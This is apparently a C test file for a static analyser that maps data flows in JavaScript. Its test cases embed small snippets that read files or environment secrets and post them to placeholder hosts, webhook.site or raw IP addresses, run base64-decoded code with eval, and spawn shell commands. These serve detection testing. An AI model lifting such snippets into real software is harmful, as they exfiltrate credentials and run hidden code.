#include "behaviour.h"
#include "platform.h"

#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#define COUNT(list) (sizeof(list) / sizeof *(list))
#define HOSTILE     ((size_t)1 << 20)
#define MOST_SECONDS 10.0
#define COLLIDING    1000u

/* A piece of code and what its map must hold: "a" an action, "a@" one at load, "a>b" a flow; with "!" in front it must not. */
typedef struct {
    const char *name;
    const char *code;
    const char *wanted;
} map_case;

static const map_case cases[] = {
    {"a file read is sent", "const fs = require('fs'); const d = fs.readFileSync('a'); fetch('https://example.invalid/', {method: 'POST', body: d});",
     "file.read>web.send web.send@ text.address>web.send !web.send>file.read"},
    {"through a field of this", "class A { load() { this.k = process.env.API_TOKEN; } go() { fetch('https://example.invalid/?' + this.k); } }",
     "env.secret>web.get !web.get@"},
    {"through an argument and a result", "function up(x) { fetch('https://example.invalid/', {method: 'POST', body: x}); } function all() { return process.env; } up(all());",
     "env.all>web.send web.send@"},
    {"through a callback", "require('fs').readFile('a', (e, t) => { require('https').request({host: 'example.invalid'}).end(t); });", "file.read>web.send"},
    {"through imported names", "import {readFileSync as r} from 'node:fs'; import ax from 'axios'; ax.post('https://example.invalid/', r('a'));", "file.read>web.send"},
    {"through the names of a pattern", "const {hostname: h, homedir} = require('os'); const {exec} = require('child_process'); exec('echo ' + h() + homedir());",
     "machine.name>program.start home.folder>program.start"},
    {"an argument too many goes nowhere", "function f(a) { let b = 1; fetch(b); } f(1, require('fs').readFileSync('a'));", "web.get file.read !file.read>web.get"},
    {"the rest of the arguments", "function f(...a) { fetch('https://example.invalid/', {method: 'POST', body: a}); } f(1, 2, require('fs').readFileSync('a'));", "file.read>web.send"},
    {"all of the environment put into a field", "const d = {}; d.env = process.env; fetch('https://example.invalid/', {method: 'POST', body: d});", "env.all>web.send"},
    {"one variable taken out of the environment", "let a; ({A: a} = process.env); process.env = {}; const {B} = process.env;", "env.one !env.all"},
    {"decoded code is run", "eval(Buffer.from(x, 'base64').toString());", "decode>code.run code.run@"},
    {"only when called", "module.exports = function () { require('child_process').exec('ls'); };", "program.start !program.start@"},
    {"called at load", "function go() { require('child_process').exec('ls'); } go();", "program.start@"},
    {"a constructor at load", "class A { constructor(x) { fetch('https://example.invalid/' + x); } } new A(require('os').hostname());", "web.get@ machine.name>web.get"},
    {"the constructor of the class above", "class A { constructor() { fetch('https://example.invalid/'); } } const B = class extends A {}; new B();", "web.get@"},
    {"a constructor called by the one below", "class A { constructor() { fetch('https://example.invalid/'); } } class B extends A { constructor() { super(); } } new B();", "web.get@"},
    {"a function under other names", "function f() { fetch('https://example.invalid/'); } const g = f, o = {h: g}; o.h();", "web.get@"},
    {"a function aside and bound", "function f() { fetch('https://example.invalid/'); } (0, f).bind(null)();", "web.get@"},
    {"a function that is only bound", "function f() { fetch('https://example.invalid/'); } module.exports = f.bind(null);", "web.get !web.get@"},
    {"a class that is only handed on", "class A { constructor() { fetch('https://example.invalid/'); } } module.exports = A; define('a', A);", "web.get !web.get@"},
    {"a method at load", "class A { #b() { fetch('https://example.invalid/'); } run() { this.#b(); } } new A().run();", "web.get@"},
    {"a method that nobody calls", "class A { run() { fetch('https://example.invalid/'); } stop() {} } new A().stop();", "web.get !web.get@"},
    {"a method of an object", "const a = {run() { fetch('https://example.invalid/'); }}; a.b = function () { a['run'](); }; a.b();", "web.get@"},
    {"through call", "(function (x) { fetch('https://example.invalid/' + x); }).call(this, require('os').hostname());", "web.get@ machine.name>web.get"},
    {"through apply", "function f(x, y) { fetch('https://example.invalid/' + y); } f.apply(null, [1, require('os').hostname()]);", "web.get@ machine.name>web.get"},
    {"a function of the same name", "function fetch() { return 1; } fetch('x');", "!web.get !web.send"},
    {"code that ends early", "const a = fetch('https://example.invalid/'", "web.get"},
    {"a module put together by code", "require(['chi', 'ld'].join(''));", "module.load"},
    {"a hidden address", "const a = atob('aHR0cDovLzguOC44LjgvY29sbGVjdA==');", "text.hidden text.ip decode"},
    {"private addresses are not told apart from none", "const a = 'http://192.168.1.1/', b = 'http://10.0.0.1/';", "!text.ip"}};

/* A piece of code with the texts "alpha" and "beta" in it, and every action that each of them has to go into. */
typedef struct {
    const char *name;
    const char *code;
    const char *alpha;
    const char *beta;
} trail_case;

static const trail_case trail_cases[] = {
    {"a text in the address, another in the body", "fetch('https://alpha.invalid/', {method: 'POST', body: 'beta'});", "web.send", "web.send"},
    {"a text that is only printed", "console.log('alpha'); fetch('https://example.invalid/beta');", "", "web.get"},
    {"through a variable and a sum", "const a = 'al' + 'x', b = 'alpha' + a; require('fs').writeFileSync(b, 'beta');", "file.write", "file.write"},
    {"through an argument", "function up(x, y) { require('child_process').exec(x); } up('alpha', 'beta');", "program.start", ""},
    {"through a result", "function a() { return 'alpha'; } fetch(a()); function b() { return 'beta'; }", "web.get", ""},
    {"through a field of this", "class A { load() { this.k = 'alpha'; this.m = 'beta'; } go() { fetch(this.k); } }", "web.get", ""},
    {"written into a request", "const r = require('https').request({host: 'beta.invalid'}); r.write('alpha');", "web.send", "web.send"},
    {"an action does not carry it on", "const a = fetch('https://alpha.invalid/'); require('fs').writeFileSync('beta', a);", "web.get file.write", "file.write"},
    {"hidden in base64", "fetch(atob('aHR0cHM6Ly9hbHBoYS5pbnZhbGlkL2Ryb3A='));", "web.get decode", ""}};

/* Pieces that are repeated until the code is HOSTILE bytes long, made to keep the analysis busy. */
static const char *const pieces[] = {"a(b)(", "f(function(x){", "x=y=z=", "[a,b]=", "a=>b=>", "require(", "a.b.c.d=", "'http://1.2.3.4.5.6.7.8.",
                                     "this.a=this.b;", "f(...a,", "`${a}", "function f(a,b,c){return f(a,b,c,f)}", "a^=b^", "process.env[", "\".\\\".",
                                     "f(f(1)(f(1)))(f(f(1)(f(1)))(f(f(1)(f(1)))(f(1))));", "x('.................................');",
                                     "a.push(a=>a(a));", "const {a:{b:[c,d]}}=a;"};

/* Returns the number of the action called by the n characters at name, or -1. */
static int find_action(const char *name, size_t n)
{
    for (int i = 0; i < BEHAVIOUR_ACTIONS; i++)
        if (strlen(behaviour_name(i)) == n && memcmp(behaviour_name(i), name, n) == 0)
            return i;
    return -1;
}

/* Returns 1 when map is as the word of n characters at s says, 0 when it is not, and -1 when the word names no action. */
static int holds(const behaviour_map *map, const char *s, size_t n)
{
    int no = s[0] == '!';
    s += no;
    n -= (size_t)no;
    const char *arrow = memchr(s, '>', n);
    int at_load = s[n - 1] == '@';
    int from = find_action(s, arrow != NULL ? (size_t)(arrow - s) : n - (size_t)at_load);
    int into = arrow != NULL ? find_action(arrow + 1, n - (size_t)(arrow + 1 - s)) : 0;
    if (from < 0 || into < 0)
        return -1;
    uint64_t bits = arrow != NULL ? map->flows[from] >> into : (at_load ? map->at_load : map->actions) >> from;
    return (int)(bits & 1) != no;
}

/* Returns bit 0 when the len bytes at s hold "alpha", and bit 1 when they hold "beta"; with a context, every bit at once. */
static uint64_t find_words(void *context, const unsigned char *s, size_t len)
{
    uint64_t found = context != NULL ? UINT64_MAX : 0;
    for (size_t i = 0; i < len; i++) {
        found |= len - i >= 5 && memcmp(s + i, "alpha", 5) == 0 ? 1 : 0;
        found |= len - i >= 4 && memcmp(s + i, "beta", 4) == 0 ? 2 : 0;
    }
    return found;
}

/* Checks where "alpha" and "beta" go in one case. Returns 1 when that is wrong, otherwise 0. */
static int check_trail(const trail_case *c)
{
    behaviour_map map = {0}, plain = {0};
    text_trails trails = {.find = find_words, .count = 2};
    size_t len = strlen(c->code);
    int failed = behaviour_add(&map, (const unsigned char *)c->code, len, &trails) != 0
                 || behaviour_add(&plain, (const unsigned char *)c->code, len, NULL) != 0 || memcmp(&map, &plain, sizeof map) != 0;
    const char *const wanted[] = {c->alpha, c->beta};
    for (int t = 0; t < 2; t++) {
        uint64_t bits = 0;
        for (const char *s = wanted[t]; *s != '\0'; s += strspn(s, " ")) {
            size_t n = strcspn(s, " ");
            int action = find_action(s, n);
            failed |= action < 0;
            bits |= action >= 0 ? UINT64_C(1) << action : 0;
            s += n;
        }
        for (int a = 0; a < BEHAVIOUR_ACTIONS; a++)
            if ((trails.into[t] >> a & 1) != (bits >> a & 1))
                printf("FAIL %s: %s %s go into %s\n", c->name, t ? "beta" : "alpha", bits >> a & 1 ? "should" : "should not",
                       behaviour_name(a));
        failed |= trails.into[t] != bits;
    }
    if (!failed)
        printf("PASS %s\n", c->name);
    return failed;
}

/* Checks one case word by word. Returns how many words are wrong. */
static int check_case(const map_case *c)
{
    behaviour_map map = {0}, again = {0};
    int every = 1;
    text_trails trails = {.find = find_words, .context = &every, .count = TRAILS_MOST};
    int failed = behaviour_add(&map, (const unsigned char *)c->code, strlen(c->code), NULL) != 0
                 || behaviour_add(&again, (const unsigned char *)c->code, strlen(c->code), &trails) != 0;
    if (memcmp(&map, &again, sizeof map) != 0) {
        printf("FAIL %s: following texts changes the map\n", c->name);
        failed++;
    }
    for (const char *s = c->wanted; *s != '\0'; s += strspn(s, " ")) {
        size_t n = strcspn(s, " ");
        int right = holds(&map, s, n);
        if (right != 1)
            printf("FAIL %s: %s%.*s\n", c->name, right < 0 ? "no such action: " : "", (int)n, s);
        failed += right != 1;
        s += n;
    }
    if (failed == 0)
        printf("PASS %s\n", c->name);
    return failed;
}

/* Maps HOSTILE bytes of piece again and again. Returns 1 when that fails or takes too long, otherwise 0. */
static int check_hostile(const char *piece)
{
    unsigned char *code = malloc(HOSTILE);
    behaviour_map map = {0};
    size_t n = strlen(piece);
    if (code == NULL)
        return 1;
    for (size_t i = 0; i < HOSTILE; i++)
        code[i] = (unsigned char)piece[i % n];
    double start = now_seconds();
    text_trails trails = {.find = find_words, .context = &n, .count = TRAILS_MOST};
    int rc = behaviour_add(&map, code, HOSTILE, &trails);
    double seconds = now_seconds() - start;
    int right = rc >= 0 && seconds < MOST_SECONDS;
    printf("%s 1 MiB of %s takes %.2f s\n", right ? "PASS" : "FAIL", piece, seconds);
    free(code);
    return !right;
}

/* Maps code that sends the environment between COLLIDING names whose FNV-1a hashes end alike. Returns 1 when that is missed. */
static int check_colliding(void)
{
    static const char sends[] = "fetch('https://example.invalid/', {method: 'POST', body: JSON.stringify(process.env)});\n";
    char *code = malloc(COLLIDING * 12 + sizeof sends);
    behaviour_map map = {0};
    size_t len = 0, found = 0;
    if (code == NULL)
        return 1;
    for (uint32_t i = 0; found < COLLIDING; i++) {
        char name[6] = {(char)('a' + i % 26), (char)('a' + i / 26 % 26), (char)('a' + i / 676 % 26), (char)('a' + i / 17576 % 26),
                        (char)('a' + i / 456976 % 26), '\0'};
        uint32_t hash = 2166136261u;
        for (const char *s = name; *s != '\0'; s++)
            hash = (hash ^ (unsigned char)*s) * 16777619u;
        if ((hash & 4095) != 77)
            continue;
        len += (size_t)sprintf(code + len, "var %s;\n", name);
        found++;
    }
    memcpy(code + len, sends, sizeof sends - 1);
    int rc = behaviour_add(&map, (const unsigned char *)code, len + sizeof sends - 1, NULL);
    int right = rc == 0 && holds(&map, "env.all>web.send", 16) == 1;
    printf("%s %u names whose hashes collide hide nothing\n", right ? "PASS" : "FAIL", COLLIDING);
    free(code);
    return !right;
}

/*
 * Maps code that hands the host's name through count functions, each defined before the one that calls it, and then sends it.
 * Returns 1 when neither the flow is found nor the result says that a limit may have hidden one, or when both are so.
 */
static int check_handed_on(int count)
{
    char *code = malloc((size_t)count * 64 + 256);
    behaviour_map map = {0};
    if (code == NULL)
        return 1;
    size_t len = (size_t)sprintf(code, "function f0(x) { fetch('https://example.invalid/' + x); }\n");
    for (int i = 1; i <= count; i++)
        len += (size_t)sprintf(code + len, "function f%d(x) { f%d(x); }\n", i, i - 1);
    len += (size_t)sprintf(code + len, "f%d(require('os').hostname());\n", count);
    int rc = behaviour_add(&map, (const unsigned char *)code, len, NULL);
    int is_found = holds(&map, "machine.name>web.get", 20) == 1;
    int right = is_found ? rc == 0 : rc == 1;
    printf("%s a name handed through %d functions is %s\n", right ? "PASS" : "FAIL", count, is_found ? "followed" : "given up, which is said");
    free(code);
    return !right;
}

/* Checks that a host is known behind so much of anything that an address may have in front. Returns how often it is not. */
static int check_padded(void)
{
    static const char *const starts[] = {"fetch('", "fetch('", "fetch('", "fetch('https:", "fetch('https://", "fetch('", "fetch('", "fetch('http:",
                                         "fetch('http://"};
    static const char *const fillers[] = {" ", "\\n", "\\x20", "/", "a", " ", "\\n", "/", "a"};
    static const char *const ends[] = {"https://webhook.site/abc');", "https://webhook.site/abc');", "https://webhook.site/abc');", "/webhook.site/abc');",
                                       "@WebHook.site/abc');", "http://45.13.22.1/a');", "http://45.13.22.1/a');", "45.13.22.1/a');", "@45.13.22.1/a');"};
    static const char *const wanted[] = {"text.catcher>web.get", "text.catcher>web.get", "text.catcher>web.get", "text.catcher>web.get", "text.catcher>web.get",
                                         "text.ip>web.get", "text.ip>web.get", "text.ip>web.get", "text.ip>web.get"};
    int failed = 0;
    for (size_t k = 0; k < COUNT(starts); k++) {
        char code[8000];
        behaviour_map map = {0};
        size_t len = strlen(starts[k]), n = strlen(fillers[k]);
        memcpy(code, starts[k], len);
        for (; len < 5000; len += n)
            memcpy(code + len, fillers[k], n);
        memcpy(code + len, ends[k], strlen(ends[k]));
        len += strlen(ends[k]);
        int right = behaviour_add(&map, (const unsigned char *)code, len, NULL) == 0 && holds(&map, wanted[k], strlen(wanted[k])) == 1;
        printf("%s %s behind 5,000 bytes of '%s' is known\n", right ? "PASS" : "FAIL", ends[k], fillers[k]);
        failed += !right;
    }
    return failed;
}

/* behaviour_add_check: checks the maps of small pieces of code, and that hostile code is mapped in time. */
int main(void)
{
    int failed = 0;
    behaviour_map nothing = {0};
    for (size_t i = 0; i < COUNT(cases); i++)
        failed += check_case(&cases[i]);
    for (size_t i = 0; i < COUNT(trail_cases); i++)
        failed += check_trail(&trail_cases[i]);
    failed += behaviour_add(&nothing, (const unsigned char *)"const a = 1 + 2; module.exports = a;", 36, NULL) != 0
              || behaviour_size(&nothing) != 0;
    printf("%s code that does nothing known has an empty map\n", behaviour_size(&nothing) == 0 ? "PASS" : "FAIL");
    failed += check_colliding() + check_handed_on(1) + check_handed_on(5) + check_handed_on(25) + check_handed_on(400) + check_padded();
    for (size_t i = 0; i < COUNT(pieces); i++)
        failed += check_hostile(pieces[i]);
    printf(failed ? "%d FAILED\n" : "ALL PASS\n", failed);
    return failed != 0;
}
